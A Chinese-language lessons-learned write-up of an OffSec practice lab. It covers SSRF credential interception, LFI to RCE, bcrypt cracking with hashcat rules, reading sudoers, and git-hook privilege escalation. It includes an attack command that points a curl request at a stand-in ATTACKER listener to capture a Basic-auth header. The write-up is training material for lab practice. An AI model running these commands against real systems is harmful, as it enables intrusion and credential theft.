# Production Lab — 解題覆盤與教訓

> Date: 2026-06-05  
> Lab: OffSec Production (Intermediate)  
> 結果: 2/2 flags, 25m 59s  
> 解法: 非預期解 (CVE-2026-31431)，後補預期解

---

## 1. 偵查階段的錯誤

### 問題：假設 Port 80 可從外部存取
- nmap 顯示 port 80 open，就直接從外部打 LFI
- 實際上 port 80 綁定在 `127.0.0.1`，應透過 SSH port forwarding 存取

### 正確做法
```bash
# SSH 登入後先確認監聽介面
ss -natpl
# 看到 127.0.0.1:80 → 需要 port forward
ssh -L 80:127.0.0.1:80 auth@TARGET
```

### 教訓
> **nmap 顯示 open 不代表能直接從外部打。SSH 進去後第一件事跑 `ss -natpl` 確認每個 port 綁定的介面。**

---

## 2. SSRF 判斷錯誤

### 問題：用 GET 測 SSRF + 用 file:// 讀檔
- 一開始用 GET 送 authURL 參數，結果全部回傳 login 頁面
- 然後用 `file:///etc/passwd` 測 SSRF，也沒反應
- 原因：Flask app 的 authURL 是對該 URL 發 GET 並**解析 JSON 回應**，file:// 回來的不是 JSON 所以會 crash 但不會回顯

### 正確做法
- SSRF 的重點不是「讀目標的檔案」
- 而是 **app 會帶著內部憑證（Basic auth header）去 GET authURL**
- 攻擊方式：把 authURL 指向自己的 listener，**攔截 Authorization header**

```bash
# 攻擊機
nc -lvnp 9000

# 觸發 SSRF
curl -X POST "http://TARGET:5000/login" \
  --data "username=test&password=test&authURL=http://ATTACKER:9000"

# nc 會收到:
# Authorization: Basic YXV0aDpTdXBlclNlY3JldFBhNTV3MHJkIQ==
```

### 教訓
> **遇到 SSRF 不要只想著讀檔。先觀察 app 會對 authURL 發什麼 request、帶什麼 header。用自己的 listener 攔截才是第一步。**

---

## 3. 忽略 hidden field 的重要線索

### 問題：沒有第一時間注意 `http://127.0.0.1:8081`
- login 頁面的 hidden field `authURL=http://127.0.0.1:8081` 是最大線索
- 8081 port 實際上沒有服務在跑 → app 預設會 request 失敗
- 這暗示 authURL 是可被覆寫的，而且 app 會對它發 request

### 教訓
> **看到 hidden field 指向 localhost 的 port，先確認該 port 是否真的在跑。如果沒在跑，代表這個參數是可以被攻擊者覆寫的。**

---

## 4. sudo -l 偵查不完整

### 問題：用 root 跑 `sudo -u james sudo -l` 要求密碼，以為 james 沒有 sudo
- 從 root shell 用 `sudo -u james sudo -l` 需要 james 的密碼
- 因為沒輸入密碼，誤判 james 無 sudo 權限
- 實際上 james 有: `(ava : ava) /usr/bin/git -C /opt/TestingRepo merge *`

### 正確做法
```bash
# 直接讀 sudoers，不要用 sudo -l
cat /etc/sudoers
cat /etc/sudoers.d/*

# 或 grep 特定使用者
grep -r "james\|ava\|auth" /etc/sudoers /etc/sudoers.d/
```

### 教訓
> **從 root 偵查 sudo 權限時，直接 `cat /etc/sudoers` 而不是用 `sudo -l`。後者需要該使用者的密碼才能正確顯示。**

---

## 5. bcrypt 破解策略

### 問題：沒有第一時間使用 rules
- 官方明確指出「cracking it like usual won't do, we need to use rules」
- 密碼 `thedecember` 不在 rockyou 原文中，是 `december` 經過 best64 rule 變體產生

### 正確做法
```bash
# 一定要加 rules
hashcat -m 3200 -r /usr/share/hashcat/rules/best64.rule hash.txt rockyou.txt

# john 也是
john --wordlist=rockyou.txt --rules=best64 hash.txt
```

### 教訓
> **bcrypt 破解失敗時，不要只換字典。先加 rules（best64 → d3ad0ne → dive）。很多 lab 密碼是字典單字的 rule 變體。**

---

## 6. Git Hook 提權的機制理解錯誤

### 問題：不清楚 hook 以誰的身份執行
- 一開始以為要等某個 cron 或 ava 自己跑 git pull
- 找不到 cron，以為需要其他觸發方式
- 實際上 james 的 sudo 就是觸發方式：`sudo -u ava git merge`

### 正確理解
- `sudo -u ava /usr/bin/git -C /opt/TestingRepo merge hacked`
- git merge 由 ava 身份執行 → post-merge hook 也以 ava 身份執行
- 不需要 cron、不需要等、不需要 ava 本人操作

### 教訓
> **看到 `sudo -u USER command` 時，想清楚：那個 command 觸發的所有子程序（包括 hooks、scripts）都會以 USER 身份執行。這就是提權路徑。**

---

## 7. 過早使用 kernel exploit（非預期解）

### 問題：LFI → RCE → CVE-2026-31431，直接跳到 root
- 用 `data://` wrapper 從 LFI 取得 www-data RCE
- 用 Copy Fail kernel exploit 直接 www-data → root
- 跳過了 SSRF、SSH、MySQL、bcrypt、Git hook 整條鏈

### 教訓
> **Lab 環境先走完預期路徑再嘗試非預期解。Kernel exploit 能 root 不代表你理解了攻擊鏈。練習的目的是學技術，不是搶速度。**

---

## 8. 工具使用問題

### 問題：在 Windows 上嘗試跑 nmap/WSL
- 一開始試圖在 Windows 上執行攻擊工具
- 使用者明確要求：**只給指令，寫成 txt/sh，讓他在 Kali 上複製執行**

### 問題：Base64 解碼在 PowerShell 上出錯
- padding 問題、編碼問題
- 浪費時間除錯 PowerShell 的 base64 處理

### 教訓
> **CTF/Lab 的所有攻擊指令都應該寫成 .sh 腳本給 Kali 執行。不要在 Windows 上做解碼或攻擊操作。**

---

## 9. 偵查輸出管理

### 問題：多條指令一起跑，輸出混在一起或被截斷
- 一次送太多指令，結果無法分辨哪段是哪個指令的輸出
- 重要資訊被截斷，反覆要求重跑

### 正確做法
- 用 `echo "===SPLIT==="` 分隔每條指令的輸出
- 關鍵指令（如 app.py 原始碼）單獨跑
- 長輸出導出到檔案：`command > /tmp/output.txt`，再 cat

### 教訓
> **偵查階段：重要指令單獨跑、單獨貼。不要一次跑 20 條指令再貼一大坨輸出。**

---

## Checklist — 下次 Lab 的標準流程

```
[ ] nmap -sC -sV -p-
[ ] 每個 web port 都 curl + gobuster/ffuf
[ ] 找到表單 → Burp/Caido 攔截，注意 hidden fields
[ ] SSRF → 先用自己的 listener 攔截，看 app 送了什麼
[ ] SSH 進去後 → ss -natpl 確認所有 port 綁定介面
[ ] 內部 port → SSH port forward
[ ] LFI → php://filter base64 讀 config
[ ] DB creds → dump users table
[ ] Hash cracking → 一定加 rules (best64)
[ ] sudo -l → 仔細看能以誰的身份跑什麼
[ ] sudo command → 想清楚 hooks/scripts/pager 的提權路徑
[ ] Git repo → 檢查 hooks 目錄寫入權限
[ ] 先走完預期路徑，再試 kernel exploit
```
